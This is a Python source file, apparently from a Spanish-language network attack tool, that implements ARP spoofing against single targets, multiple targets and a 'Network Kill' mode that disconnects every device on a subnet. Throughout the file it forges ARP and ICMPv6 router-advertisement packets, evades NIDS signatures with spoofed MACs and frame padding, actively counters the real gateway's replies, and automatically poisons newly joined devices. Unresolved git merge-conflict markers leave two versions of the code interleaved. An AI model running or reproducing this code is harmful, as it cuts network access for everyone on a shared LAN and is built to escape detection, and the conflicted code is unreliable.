    # ── Resolución y Selección de MAC Origen (Blackhole Dinámico / OUI) ─
    def _resolver_mac_src(self, oui, active_iface):
        """Resuelve la MAC a emplear como atacante/falsa.

        Por defecto utiliza el Modo Blackhole LAA Dinámico (RFC 7042), generando una MAC
        aleatoria única por sesión para erradicar firmas NIDS estáticas de Snort/Suricata.
        """
        oui_str = str(oui or "").lower().strip()
        if "propia" in oui_str:
            try:
                from scapy.all import get_if_hwaddr
                return get_if_hwaddr(active_iface), "MAC Propia (Captura/MITM)"
            except Exception:
                return _mac_propia(), "MAC Propia"
        elif "apple" in oui_str:
            return _mac_aleatoria("apple"), "Apple OUI Spoof"
        elif "samsung" in oui_str:
            return _mac_aleatoria("samsung"), "Samsung OUI Spoof"
        elif "gen" in oui_str:
            return _mac_aleatoria("generic"), "Genérica OUI Spoof"
        else:
            # MAC realista con OUI de fabricante real (evasión máxima — invisible en Wireshark/Zeek)
            mac_dinamica = _generar_mac_realista()
            return mac_dinamica, f"OUI Realista ({mac_dinamica} — Evasión NIDS/Sin Firma LAA)"

    # ── Dual-Vector Packet Builders con Sanitización de Padding ────────
    def _pkts_envenenar_victima(self, ip_dst, mac_dst, gateway, mac_src):
        """Dual-Vector (op=1 Request + op=2 Reply) con sanitización de relleno de trama (Padding).

        Añade Padding(load=b'\\x00' * 18) para garantizar 60 bytes en cable exactos,
        eliminando la huella digital de Scapy en analizadores NIDS.
        """
        if not _is_unicast_mac(mac_dst):
            return []
        from scapy.all import Ether, ARP, Padding
        # Vector A: ARP Request (op=1) — obliga al SO a registrar al router en mac_src para responder
        p_req = (Ether(src=mac_src, dst=mac_dst) /
                 ARP(op=1, psrc=gateway, hwsrc=mac_src, pdst=ip_dst, hwdst="00:00:00:00:00:00") /
                 Padding(load=b'\x00' * 18))
        # Vector B: ARP Reply (op=2) — sobrescribe la caché en sistemas que aceptan respuestas directas
        p_rep = (Ether(src=mac_src, dst=mac_dst) /
                 ARP(op=2, psrc=gateway, hwsrc=mac_src, pdst=ip_dst, hwdst=mac_dst) /
                 Padding(load=b'\x00' * 18))
        return [p_req, p_rep]

    def _pkts_envenenar_gateway(self, ip_victima, mac_gw, gateway, mac_src):
        """Dual-Vector (op=1 Request + op=2 Reply) para envenenar el gateway con sanitización de relleno."""
        if not _is_unicast_mac(mac_gw):
            return []
        from scapy.all import Ether, ARP, Padding
        p_req = (Ether(src=mac_src, dst=mac_gw) /
                 ARP(op=1, psrc=ip_victima, hwsrc=mac_src, pdst=gateway, hwdst="00:00:00:00:00:00") /
                 Padding(load=b'\x00' * 18))
        p_rep = (Ether(src=mac_src, dst=mac_gw) /
                 ARP(op=2, psrc=ip_victima, hwsrc=mac_src, pdst=gateway, hwdst=mac_gw) /
                 Padding(load=b'\x00' * 18))
        return [p_req, p_rep]

    # ── Supresión de IPv6 (Router Advertisement Lifetime = 0) ──────────
    def _pkt_suprimir_ipv6(self, mac_dst, mac_src):
        """Construye un paquete ICMPv6 Router Advertisement con Lifetime = 0."""
        if not _is_unicast_mac(mac_dst):
            return None
        try:
            from scapy.all import Ether
            from scapy.layers.inet6 import IPv6, ICMPv6ND_RA, ICMPv6NDOptSrcLLAddr
            return (Ether(src=mac_src, dst=mac_dst) /
                    IPv6(dst="ff02::1") /
                    ICMPv6ND_RA(routerlifetime=0, chlim=64, prf="Medium") /
                    ICMPv6NDOptSrcLLAddr(lladdr=mac_src))
        except Exception:
            return None

    # ── Comprobación Previa de Defensas de Red (DAI / 802.1Q) ──────────
    def _verificar_defensas_red(self, active_iface, gateway, write_callback) -> bool:
        """Comprobación pasiva previa (DAI, VLANs 802.1Q, port security) para prevenir bloqueo de puerto.

        Returns:
            True si se detecta un switch gestionado (802.1Q o STP activo).
            False si el entorno es estándar sin bloqueos aparentes.
            En redes gestionadas se desactiva GARP automáticamente para evitar DAI.
        """
        try:
            from scapy.all import sniff, Dot1Q, STP
            write_callback("  🔍 Verificando entorno de red (VLANs 802.1Q / Port Security)...\n")
            pkts = sniff(iface=active_iface, timeout=0.6, store=True, count=10)
            has_dot1q = any(Dot1Q in p for p in pkts)
            has_stp = any(STP in p for p in pkts)
            if has_dot1q:
                write_callback("  ⚠ Advertencia: Detectadas tramas 802.1Q (VLAN etiquetada). Switch gestionado activo.\n")
                write_callback("  ⚠ GARP desactivado automáticamente para evitar alerta DAI.\n")
                self.logger.log("[ARP] VLAN 802.1Q detectada. Precaución con DAI / Port Security.", "warn")
                return True
            elif has_stp:
                write_callback("  ℹ Info: Switch gestionado detectado (STP activo). Inyección espaciada con sigilo.\n")
                return True
            else:
                write_callback("  ✔ Entorno verificado: Tráfico estándar sin bloqueos aparentes de DAI / 802.1Q\n")
                return False
        except Exception:
            return False

    # ── Inicio de Ataque Single-Target ────────────────────────────────
    def start_attack(self, objetivo, gateway, interval_base, stealth, jitter,
                     oui, seguimiento, write_callback, stop_callback, garp=False,
                     ipv6_kill=True, pinning=True, pasivo=False, ncsi_evasion=False,
                     volatil=True):
        """Inicia el ataque de ARP spoofing bidireccional (single-target)."""
        if not self._check_scapy(write_callback):
            return False

        my_id, my_stop, prev_thread = self._begin_session(volatil)
        t = threading.Thread(
            target=self._arp_loop,
            args=(objetivo, gateway, interval_base, stealth, jitter,
                  oui, seguimiento, write_callback, stop_callback, garp,
                  ipv6_kill, pinning, pasivo, ncsi_evasion,
                  my_id, my_stop, prev_thread),
            daemon=True
        )
        self._register_worker(my_id, t)
        t.start()
        return True

    # ── Inicio de Ataque Multi-Target ─────────────────────────────────
    def start_multi_attack(self, targets_list, gateway, interval_base,
                           stealth, jitter, oui, write_callback,
                           stop_callback, garp=False, ipv6_kill=True, pinning=True,
                           pasivo=False, ncsi_evasion=False, volatil=True):
        """Inicia ataque ARP bidireccional a múltiples objetivos simultáneamente."""
        if not self._check_scapy(write_callback):
            return False

        my_id, my_stop, prev_thread = self._begin_session(volatil)
        t = threading.Thread(
            target=self._multi_arp_loop,
            args=(targets_list, gateway, interval_base, stealth, jitter,
                  oui, write_callback, stop_callback, garp,
                  ipv6_kill, pinning, pasivo, ncsi_evasion,
                  my_id, my_stop, prev_thread),
            daemon=True
        )
        self._register_worker(my_id, t)
        t.start()
        return True

    def stop_attack(self, write_callback):
        """Detiene el ataque de ARP spoofing de forma inmediata."""
        with self._session_lock:
            was_active = _estado["arp"].is_set() and not self._stop_event.is_set()
            _estado["arp"].clear()
            self._stop_event.set()
        if was_active:
            write_callback("● Deteniendo y restaurando ARP...\n")
            self.logger.log("[ARP] Ataque detenido.", "warn")

    # ── Inicio de Ataque Network Kill (Toda la Red Automático) ────────
    def start_network_kill(self, gateway, interval_base, stealth, jitter,
                           oui, write_callback, stop_callback, garp=False,
                           ipv6_kill=True, pinning=True, pasivo=False,
                           ncsi_evasion=False, volatil=True):
        """Escanea automáticamente la red y ataca TODOS los dispositivos para cortar internet a toda la subred.

        Network Kill ignora stealth/jitter/pasivo/ncsi para garantizar corte total.
        Máxima cobertura:
          1. Escaneo agresivo multi-fase (ARP sweep + caché local) para descubrir el 100% de hosts.
          2. Re-descubrimiento periódico de nuevos dispositivos que se conecten durante el ataque.
          3. Envenenamiento masivo por lotes (batch sendp) para mínima latencia entre paquetes.
          4. Intervalo corto fijo (~1 s) + interceptor reactivo del gateway para corte permanente.
        """
        if not self._check_scapy(write_callback):
            return False

        my_id, my_stop, prev_thread = self._begin_session(volatil)
        t = threading.Thread(
            target=self._network_kill_loop,
            args=(gateway, interval_base, stealth, jitter, oui,
                  write_callback, stop_callback, garp, ipv6_kill,
                  pinning, pasivo, ncsi_evasion,
                  my_id, my_stop, prev_thread),
            daemon=True
        )
        self._register_worker(my_id, t)
        t.start()
        return True

    # ── Loop Network Kill (toda la red) ───────────────────────────────
    def _network_kill_loop(self, gateway, interval_base, stealth, jitter,
                           oui, write_callback, stop_callback, garp=False,
                           ipv6_kill=True, pinning=True, pasivo=False,
                           ncsi_evasion=False, session_id=None,
                           stop_event=None, prev_thread=None):
        """Loop principal de Network Kill: corta internet a TODA la red.

        Diseñado para MÁXIMA EFECTIVIDAD (no sigilo):
          - Envío por lotes (batch) de TODOS los paquetes en una sola llamada sendp.
          - Intervalo corto (~1.0 s) + interceptor reactivo de gateway.
          - Inyección inicial triple para saturar las cachés ARP antes de que reaccionen.
          - Re-inyección continua sin pausas de evasión (stealth/pasivo/NCSI ignorados).
        """
        stop_event = stop_event or threading.Event()
        if not self._wait_previous_worker(prev_thread, stop_event, write_callback):
            return

        try:
            from scapy.all import sendp, conf
        except ImportError:
            return

        # 1. Enlace estricto de interfaz
        scapy_iface, win_name, win_index, _, _ = self._get_active_iface_info(gateway)
        active_iface = scapy_iface or conf.iface
        conf.iface = active_iface

        # 2. Desactivar IP forwarding nativo (corte total garantizado)
        self._disable_ip_forwarding(write_callback)

        # 3. MAC de ataque
        mac_src, modo_mac_txt = self._resolver_mac_src(oui, active_iface)

        # 4. MAC real del gateway
        mac_gw_real = _obtener_mac(gateway)

        # 5. Blindaje ARP Local nativo
        iface_for_pinning = win_index or win_name
        if pinning and mac_gw_real:
            self._activar_blindaje_arp(iface_for_pinning, gateway, mac_gw_real, write_callback)

        # 6. Verificación pasiva previa de defensas de red
        entorno_gestionado = self._verificar_defensas_red(active_iface, gateway, write_callback)

        # 7. ESCANEO AGRESIVO MULTI-FASE para descubrir TODOS los hosts
        write_callback("─" * 48 + "\n")
        write_callback("☠ NETWORK KILL — Corte de Internet a Toda la Red\n")
        write_callback("─" * 48 + "\n")
        write_callback("» Fase 1: Escaneando toda la subred (descubrimiento agresivo)...\n")

        from modulos.discovery import _subred_local
        rango = _subred_local()
        write_callback(f"» Rango de red: {rango}\n")

        # Escaneo con timeout generoso para capturar dispositivos lentos
        dispositivos = _scan_rango(rango, timeout=6)

        ip_local = _cfg.IP_LOCAL
        targets = {}
        for ip, mac in dispositivos:
            if ip == gateway or ip == ip_local or not _is_unicast_mac(mac):
                continue
            fab = _fabricante_mac(mac)
            targets[ip] = {
                "mac": mac,
                "fabricante": fab,
                "online": True,
            }

        # Segundo barrido rápido para dispositivos que no respondieron al primero
        write_callback("» Fase 2: Barrido de confirmación (dispositivos lentos)...\n")
        dispositivos2 = _scan_rango(rango, timeout=3)
        nuevos = 0
        for ip, mac in dispositivos2:
            if ip == gateway or ip == ip_local or not _is_unicast_mac(mac):
                continue
            if ip not in targets:
                fab = _fabricante_mac(mac)
                targets[ip] = {
                    "mac": mac,
                    "fabricante": fab,
                    "online": True,
                }
                nuevos += 1
        if nuevos > 0:
            write_callback(f"  + {nuevos} dispositivo(s) adicional(es) descubierto(s) en 2ª fase\n")

        if not targets:
            write_callback("✗ No se encontraron dispositivos en la red.\n")
            self.logger.log("[ARP NetKill] Sin dispositivos.", "err")
            self._restore_ip_forwarding(write_callback)
            self._desactivar_blindaje_arp(write_callback)
            if self._is_current_session(session_id):
                stop_callback()
            return

        lock = threading.Lock()

        # Mostrar todos los dispositivos descubiertos
        write_callback("─" * 48 + "\n")
        write_callback(f"☠ ATACANDO {len(targets)} DISPOSITIVO(S) — RED COMPLETA\n")
        write_callback("─" * 48 + "\n")
        for ip, info in sorted(targets.items(), key=lambda x: [int(p) for p in x[0].split('.')]):
            fab = info["fabricante"]
            fab_txt = f" — {fab}" if fab != "Desconocido" else ""
            write_callback(f"  ☠ {ip}  ({info['mac']}){fab_txt}\n")
        write_callback("─" * 48 + "\n")
        write_callback(f"» Gateway:   {gateway}  ({mac_gw_real or '?'})\n")
        write_callback(f"» Interfaz:  {win_name or active_iface} (enlace estricto)\n")
        write_callback(f"» MAC spoof: {mac_src}  [{modo_mac_txt}]\n")
        write_callback(f"» Vector:    DUAL-VECTOR (op=1 + op=2) · Batch Masivo · Padding Sanitizado\n")
        write_callback(f"» Modo:      NETWORK KILL — Corte TOTAL (stealth/pasivo desactivados)\n")
        if ipv6_kill:
            write_callback(f"» IPv6:      SUPRESIÓN ACTIVA (ICMPv6 RA Lifetime=0)\n")
        write_callback(f"» Intervalo: ~1s fijo + interceptor reactivo (máxima presión ARP)\n")
        write_callback(f"» Re-scan:   Cada 60s (descubrimiento de nuevos dispositivos)\n")
        write_callback("─" * 48 + "\n")
        self.logger.log(f"[ARP NetKill] Iniciado → {len(targets)} víctimas en {rango}", "warn")

        # Registrar sesión activa para restauración de emergencia
        session_tracker = _ActiveARPSession(
            self, [(ip, info["mac"]) for ip, info in targets.items()],
            gateway, mac_gw_real, active_iface, iface_for_pinning
        )
        _register_active_session(session_tracker)

        # ── Interceptor de Gateway Real (hilo dedicado) ──
        # Contrarresta INMEDIATAMENTE cualquier ARP reply/request legítimo
        # del router real que restauraría la caché de las víctimas.
        threading.Thread(
            target=self._network_kill_gw_interceptor,
            args=(targets, lock, gateway, mac_gw_real, mac_src,
                  active_iface, write_callback, stop_event),
            daemon=True
        ).start()

        # Hilo de re-descubrimiento periódico de nuevos dispositivos
        threading.Thread(
            target=self._network_kill_rediscovery,
            args=(targets, lock, gateway, mac_src, mac_gw_real,
                  active_iface, ipv6_kill, rango, write_callback, session_tracker, stop_event),
            daemon=True
        ).start()

        try:
            # ── INYECCIÓN INICIAL AGRESIVA (triple burst) ──
            write_callback(f"  ⚡ Inyección inicial agresiva → {len(targets)} dispositivos × 3 ráfagas...\n")
            for burst in range(3):
                if stop_event.is_set() or not _estado["arp"].is_set():
                    break
                batch = []
                for ip, info in targets.items():
                    pkts_v = self._pkts_envenenar_victima(ip, info["mac"], gateway, mac_src)
                    if pkts_v:
                        batch.extend(pkts_v)
                    if mac_gw_real:
                        pkts_g = self._pkts_envenenar_gateway(ip, mac_gw_real, gateway, mac_src)
                        if pkts_g:
                            batch.extend(pkts_g)
                    if ipv6_kill:
                        pkt_ra = self._pkt_suprimir_ipv6(info["mac"], mac_src)
                        if pkt_ra:
                            batch.append(pkt_ra)
                if batch:
                    sendp(batch, iface=active_iface, verbose=0)
                if stop_event.wait(timeout=0.3):
                    break
            if not stop_event.is_set() and _estado["arp"].is_set():
                write_callback("  ✔ Toda la red envenenada — corte de internet activo\n")

            # ── BUCLE PRINCIPAL DE NETWORK KILL ──
            # Intervalo corto: mantiene las cachés ARP envenenadas permanentemente.
            # El interceptor de gateway se encarga de las respuestas legítimas entre ciclos.
            _NK_INTERVAL = 1.0   # 1 segundo entre ciclos
            ciclo = 0
            n_pkts = len(targets) * 5 * 3  # paquetes de la inyección inicial
            while not stop_event.is_set() and _estado["arp"].is_set():
                ciclo += 1

                with lock:
                    ips_activos = [
                        (ip, info) for ip, info in targets.items()
                        if info.get("online")
                    ]
                    total_victimas = len(targets)

                if not ips_activos:
                    if stop_event.wait(timeout=2):
                        break
                    continue

                # ── Construir lote masivo de paquetes ──
                batch = []
                for ip, info in ips_activos:
                    # Envenenar víctima: "el gateway está en mac_src (falsa)"
                    pkts_v = self._pkts_envenenar_victima(ip, info["mac"], gateway, mac_src)
                    if pkts_v:
                        batch.extend(pkts_v)
                    # Envenenar gateway: "la víctima está en mac_src (falsa)"
                    if mac_gw_real:
                        pkts_g = self._pkts_envenenar_gateway(ip, mac_gw_real, gateway, mac_src)
                        if pkts_g:
                            batch.extend(pkts_g)
                    # Supresión IPv6 cada 3 ciclos
                    if ipv6_kill and ciclo % 3 == 0:
                        pkt_ra = self._pkt_suprimir_ipv6(info["mac"], mac_src)
                        if pkt_ra:
                            batch.append(pkt_ra)

                # ── Enviar TODO el lote de golpe (batch atómico) ──
                if batch:
                    sendp(batch, iface=active_iface, verbose=0)
                    n_pkts += len(batch)

                write_callback(
                    f"  ☠ ciclo #{ciclo:4d} → {len(ips_activos)}/{total_victimas} víctimas "
                    f"({n_pkts} pkts) — RED COMPLETA\n"
                )
                if ciclo % 10 == 0:
                    self.logger.log(
                        f"[ARP NetKill] ciclo #{ciclo} → {len(ips_activos)}/{total_victimas} víctimas", "pkt"
                    )

                # GARP unicast
                if garp and not entorno_gestionado and ciclo % _GARP_CADA == 0:
                    active_macs = [info["mac"] for _, info in ips_activos]
                    self._enviar_garp(gateway, mac_src, active_macs, active_iface, write_callback)

                # Verificación de muestra
                if ciclo % _VERIFICAR_CADA == 0 and ips_activos:
                    muestra = random.choice(ips_activos)
                    ok = self._verificar_efectividad_unicast(muestra[0], muestra[1]["mac"], active_iface)
                    if ok:
                        write_callback(f"  ✔ Verificación: {muestra[0]} sin internet\n")

                # ── Intervalo fijo corto — máxima presión ARP (despertar instantáneo al detener) ──
                if stop_event.wait(timeout=_NK_INTERVAL):
                    break

        except Exception as e:
            write_callback(f"✗ Error: {e}\n")
            self.logger.log(f"[ARP NetKill] Error: {e}", "err")
        finally:
            _unregister_active_session(session_tracker)
            write_callback(f"⟳ Restaurando ARP de {len(targets)} dispositivo(s) + gateway...\n")
            with lock:
                snap = dict(targets)
            for ip, info in snap.items():
                self._restore_arp(ip, gateway, info["mac"], mac_gw_real, active_iface, write_callback)
            write_callback("✔ Tablas ARP de toda la red restauradas.\n")
            self._restore_ip_forwarding(write_callback)
            self._desactivar_blindaje_arp(write_callback)
            if self._is_current_session(session_id):
                stop_callback()

    # ── Interceptor de Gateway Real para Network Kill ──────────────────
    def _network_kill_gw_interceptor(self, targets, lock, gateway,
                                     mac_gw_real, mac_src, active_iface,
                                     write_callback, stop_event=None):
        """Intercepta en tiempo real TODA actividad ARP del gateway real y la contrarresta.

        Este hilo es la pieza clave para mantener el corte de internet permanente.
        Sin él, el router real responde a las peticiones ARP de las víctimas con su
        MAC legítima, restaurando la caché y devolviendo internet en milisegundos.

        Intercepta:
          - ARP Reply (op=2) del gateway real → re-envenena a la víctima (o a todas si es GARP)
          - ARP Request (op=1) del gateway real → re-envenena al gateway + víctima mencionada
          - ARP Request (op=1) de cualquier víctima preguntando por el gateway →
            envía reply falso ANTES que el gateway real pueda responder
        """
        try:
            from scapy.all import sniff, ARP, Ether, sendp
        except ImportError:
            return

        stop_event = stop_event or threading.Event()
        mac_gw_norm = (mac_gw_real or "").lower().replace("-", ":")
        mac_src_norm = mac_src.lower().replace("-", ":")

        def _interceptar(pkt):
            if stop_event.is_set() or not _estado["arp"].is_set():
                return
            try:
                if not pkt.haslayer(ARP):
                    return
                arp_layer = pkt[ARP]
                pkt_hwsrc = (arp_layer.hwsrc or "").lower().replace("-", ":")
                pkt_psrc = arp_layer.psrc or ""
                pkt_pdst = arp_layer.pdst or ""
                eth_dst = (pkt[Ether].dst or "").lower().replace("-", ":") if pkt.haslayer(Ether) else ""

                # Ignorar nuestros propios paquetes
                if pkt_hwsrc == mac_src_norm:
                    return

                with lock:
                    snapshot = {ip: dict(info) for ip, info in targets.items()
                                if info.get("online")}

                # ─── CASO 1: ARP Reply (op=2) del gateway real ───
                # El router respondió a una víctima (o envió GARP broadcast) con su MAC real.
                if arp_layer.op == 2 and pkt_psrc == gateway and (not mac_gw_norm or pkt_hwsrc == mac_gw_norm):
                    if pkt_pdst in snapshot:
                        victim_mac = snapshot[pkt_pdst]["mac"]
                        pkts = self._pkts_envenenar_victima(
                            pkt_pdst, victim_mac, gateway, mac_src)
                        if pkts:
                            sendp(pkts, iface=active_iface, verbose=0)
                    elif eth_dst == "ff:ff:ff:ff:ff:ff" or pkt_pdst == gateway:
                        batch = []
                        for ip_v, info_v in snapshot.items():
                            batch.extend(self._pkts_envenenar_victima(
                                ip_v, info_v["mac"], gateway, mac_src))
                        if batch:
                            sendp(batch, iface=active_iface, verbose=0)
                    return

                # ─── CASO 2: ARP Request (op=1) del gateway real ───
                # El gateway pregunta "¿quién tiene [victim_ip]?"
                if arp_layer.op == 1 and pkt_psrc == gateway and (not mac_gw_norm or pkt_hwsrc == mac_gw_norm):
                    if pkt_pdst in snapshot and mac_gw_norm:
                        pkts_g = self._pkts_envenenar_gateway(
                            pkt_pdst, mac_gw_norm, gateway, mac_src)
                        if pkts_g:
                            sendp(pkts_g, iface=active_iface, verbose=0)
                    return

                # ─── CASO 3: Víctima pregunta por el gateway (op=1) ───
                # Responder lo más rápido posible (incluyendo probes con psrc=0.0.0.0)
                if arp_layer.op == 1 and pkt_pdst == gateway:
                    victim_ip = pkt_psrc if pkt_psrc in snapshot else None
                    victim_mac = snapshot[victim_ip]["mac"] if victim_ip else None
                    if not victim_ip:
                        for ip_v, info_v in snapshot.items():
                            if (info_v["mac"] or "").lower().replace("-", ":") == pkt_hwsrc:
                                victim_ip = ip_v
                                victim_mac = info_v["mac"]
                                break
                    if victim_ip and victim_mac:
                        pkts = self._pkts_envenenar_victima(
                            victim_ip, victim_mac, gateway, mac_src)
                        if pkts:
                            sendp(pkts[1:2], iface=active_iface, verbose=0)
                    return

            except Exception:
                pass

        try:
            sniff(
                filter="arp",
                prn=_interceptar,
                stop_filter=lambda _: stop_event.is_set() or not _estado["arp"].is_set(),
                store=False,
                iface=active_iface
            )
        except Exception:
            pass

    def _network_kill_rediscovery(self, targets, lock, gateway, mac_src,
                                  mac_gw_real, active_iface, ipv6_kill,
                                  rango, write_callback, session_tracker,
                                  stop_event=None):
        """Re-escanea periódicamente la red para detectar y atacar nuevos dispositivos automáticamente.

        Se ejecuta cada 60 segundos. Los nuevos dispositivos que se conecten a la red
        son descubiertos e incorporados automáticamente al ataque sin intervención del usuario.
        """
        try:
            from scapy.all import sendp
        except ImportError:
            return

        stop_event = stop_event or threading.Event()
        while not stop_event.is_set() and _estado["arp"].is_set():
            if stop_event.wait(timeout=60) or not _estado["arp"].is_set():
                return

            try:
                dispositivos = _scan_rango(rango, timeout=4)
                ip_local = _cfg.IP_LOCAL
                nuevos = []

                with lock:
                    for ip, mac in dispositivos:
                        if ip == gateway or ip == ip_local or not _is_unicast_mac(mac):
                            continue
                        if ip not in targets:
                            fab = _fabricante_mac(mac)
                            targets[ip] = {
                                "mac": mac,
                                "fabricante": fab,
                                "online": True,
                            }
                            nuevos.append((ip, mac, fab))
                        else:
                            # Actualizar estado a online si se había marcado como offline
                            if not targets[ip].get("online"):
                                targets[ip]["online"] = True

                if nuevos:
                    write_callback(f"\n  🆕 +{len(nuevos)} nuevo(s) dispositivo(s) detectado(s):\n")
                    for ip, mac, fab in nuevos:
                        fab_txt = f" — {fab}" if fab != "Desconocido" else ""
                        write_callback(f"  ☠ {ip}  ({mac}){fab_txt}\n")

                    # Actualizar session_tracker con los nuevos targets
                    session_tracker.targets = [(ip, info["mac"]) for ip, info in targets.items()]

                    # Envenenamiento inmediato de los nuevos dispositivos
                    for ip, mac, _ in nuevos:
                        for i in range(2):
                            pkts_v = self._pkts_envenenar_victima(ip, mac, gateway, mac_src)
                            if pkts_v:
                                sendp(pkts_v, iface=active_iface, verbose=0)
                            if mac_gw_real:
                                pkts_g = self._pkts_envenenar_gateway(ip, mac_gw_real, gateway, mac_src)
                                if pkts_g:
                                    sendp(pkts_g, iface=active_iface, verbose=0)
                            if ipv6_kill and i == 0:
                                pkt_ra = self._pkt_suprimir_ipv6(mac, mac_src)
                                if pkt_ra:
                                    sendp(pkt_ra, iface=active_iface, verbose=0)
                            time.sleep(0.05)

                    write_callback(f"  ✔ Nuevos dispositivos envenenados — total activo: {len(targets)}\n")
                    self.logger.log(
                        f"[ARP NetKill] Re-scan: +{len(nuevos)} nuevos → {len(targets)} total", "warn"
                    )

            except Exception:
                pass

    def diagnosticar(self, objetivo, write_callback, done_callback=None):
        """Pre-resuelve un objetivo (IP/MAC/hostname) sin atacar."""
=======

        if not self._scapy_available:
            return False

        _estado["arp"].set()
        threading.Thread(
            target=self._arp_loop,
            args=(objetivo, gateway, interval_base, stealth, jitter,
                  oui, seguimiento, write_callback, stop_callback, garp),
            daemon=True
        ).start()
        return True

    # ── Multi-target ─────────────────────────────────────────────────
    def start_multi_attack(self, targets_list, gateway, interval_base,
                           stealth, jitter, oui, write_callback,
                           stop_callback, garp=False):
        """Inicia ataque ARP a múltiples objetivos simultáneamente.

        Args:
            targets_list: lista de IPs/MACs/hostnames, o "*" para
                          toda la subred (excluye gateway y propia IP).
            garp: si True, envía Gratuitous ARP broadcast periódicamente.
        """
        if not hasattr(self, '_scapy_available'):
            try:
                from scapy.all import Ether, ARP, sendp, sniff
                self._scapy_available = True
            except ImportError:
                self._scapy_available = False
                write_callback("✗ Scapy no disponible.\n")
                return False

        if not self._scapy_available:
            return False

        _estado["arp"].set()
        threading.Thread(
            target=self._multi_arp_loop,
            args=(targets_list, gateway, interval_base, stealth, jitter,
                  oui, write_callback, stop_callback, garp),
            daemon=True
        ).start()
        return True

    def stop_attack(self, write_callback):
        """Detiene el ataque de ARP spoofing."""
        _estado["arp"].clear()
        write_callback("● Deteniendo y restaurando ARP...\n")
        self.logger.log("[ARP] Ataque detenido.", "warn")

    def diagnosticar(self, objetivo, write_callback, done_callback=None):
        """Pre-resuelve un objetivo (IP/MAC/hostname) sin atacar.

        Muestra en la salida el modo detectado, la IP actual, la MAC,
        el método de resolución y el fabricante. Se ejecuta en un hilo propio.
        """
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        def _run():
            write_callback(f"» Resolviendo objetivo '{objetivo}'...\n")
            write_callback("─" * 48 + "\n")
            modo = clasificar_objetivo(objetivo)
            if modo is None:
                write_callback("✗ Objetivo vacío.\n")
            elif modo == "ip":
                mac = _obtener_mac(objetivo)
                fab = _fabricante_mac(mac) if mac else "—"
                write_callback(f"  Modo:       IP fija\n")
                write_callback(f"  IP:         {objetivo}\n")
                write_callback(f"  MAC:        {mac or 'sin respuesta ARP'}\n")
                write_callback(f"  Fabricante: {fab}\n")
            elif modo == "mac":
                ip, metodo = _buscar_ip_por_mac(objetivo)
                fab = _fabricante_mac(objetivo)
                write_callback(f"  Modo:       MAC de hardware\n")
                write_callback(f"  MAC:        {_normalizar_mac(objetivo)}\n")
                write_callback(f"  Fabricante: {fab}\n")
                write_callback(f"  IP:         {ip or 'no encontrada en la subred'}\n")
                if ip:
                    write_callback(f"  Vía:        {metodo}\n")
                    write_callback(f"  ✔ La MAC responde actualmente en {ip}\n")
                else:
                    write_callback(f"  Pipeline: caché ARP → unicast → scan L2\n")
                    write_callback(f"  ⚠ Ningún método localizó la MAC.\n")
<<<<<<< HEAD
                    write_callback(f"    ¿Dispositivo apagado, fuera de rango o con aleatorización MAC activa?\n")
=======
                    write_callback(f"    ¿Dispositivo apagado, fuera de rango o\n")
                    write_callback(f"    con aleatorización MAC activa?\n")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            else:
                ip, metodo = _resolver_hostname(objetivo)
                write_callback(f"  Modo:       Hostname (mDNS / NetBIOS / LLMNR)\n")
                write_callback(f"  Host:       {objetivo}\n")
                write_callback(f"  IP:         {ip or 'no resuelto'}\n")
                if ip:
                    mac = _obtener_mac(ip)
                    fab = _fabricante_mac(mac) if mac else "—"
                    write_callback(f"  Vía:        {metodo}\n")
                    write_callback(f"  MAC:        {mac or 'sin respuesta ARP'}\n")
                    write_callback(f"  Fabricante: {fab}\n")
                else:
                    write_callback(f"  Protocolos: mDNS + NetBIOS + LLMNR (paralelo)\n")
                    write_callback(f"  ⚠ No respondió a ningún protocolo.\n")
<<<<<<< HEAD
=======
                    write_callback(f"    ¿Nombre correcto? ¿Misma subred?\n")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            write_callback("─" * 48 + "\n")
            if done_callback:
                done_callback()

        threading.Thread(target=_run, daemon=True).start()

<<<<<<< HEAD
    # ── Loop principal (Single-Target) ────────────────────────────────
    def _arp_loop(self, objetivo, gateway, interval_base, stealth, jitter,
                  oui, seguimiento, write_callback, stop_callback, garp=False,
                  ipv6_kill=True, pinning=True, pasivo=False, ncsi_evasion=False,
                  session_id=None, stop_event=None, prev_thread=None):
        """Loop principal del ataque ARP Single-Target con Burst Smoothing y evasión avanzada."""
        stop_event = stop_event or threading.Event()
        if not self._wait_previous_worker(prev_thread, stop_event, write_callback):
            return

        try:
            from scapy.all import sendp, conf
        except ImportError:
            return

        # 1. Enlace estricto de interfaz (evita adaptadores virtuales VMware/VirtualBox/VPN)
        scapy_iface, win_name, win_index, _, _ = self._get_active_iface_info(gateway)
        active_iface = scapy_iface or conf.iface
        conf.iface = active_iface

        # 2. Desactivar IP forwarding nativo (cero powershell)
        self._disable_ip_forwarding(write_callback)

        # 3. Determinar MAC de ataque (Modo Blackhole Dinámico LAA por defecto)
        mac_src, modo_mac_txt = self._resolver_mac_src(oui, active_iface)

        # 4. Resolver objetivo (IP / MAC / hostname)
=======
    # ── Loop principal (single-target) ───────────────────────────────
    def _arp_loop(self, objetivo, gateway, interval_base, stealth, jitter,
                  oui, seguimiento, write_callback, stop_callback, garp=False):
        """Loop principal del ataque ARP.

        Técnica BIDIRECCIONAL (corte total):
          1. Se envenena a la VÍCTIMA → le decimos que el gateway
             está en nuestra MAC. La víctima envía su tráfico a
             nosotros → nosotros lo descartamos.
          2. Se envenena al GATEWAY → le decimos que la víctima
             está en nuestra MAC. El gateway envía las respuestas
             a nosotros → nosotros las descartamos.
          3. IP forwarding desactivado → no reenviamos nada.

          Resultado: la víctima NO puede enviar ni recibir NADA.
          Internet cortado COMPLETAMENTE en ambas direcciones.
        """
        try:
            from scapy.all import Ether, ARP, sendp
        except ImportError:
            return

        # Desactivar IP forwarding para corte total
        self._disable_ip_forwarding(write_callback)

        # Elegir MAC de ataque — SIEMPRE explícita, nunca None
        # Cuando es None, Scapy auto-rellena pero en Windows/Npcap puede
        # haber inconsistencias entre Ether.src y ARP.hwsrc.
        if oui != "ninguno":
            mac_src = _mac_aleatoria(oui)
        else:
            # Obtener la MAC real que Scapy usará en la interfaz activa
            try:
                from scapy.all import get_if_hwaddr, conf
                mac_src = get_if_hwaddr(conf.iface)
            except Exception:
                mac_src = _mac_propia()

        # ── Resolver objetivo (IP / MAC / hostname) ──────────────────
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
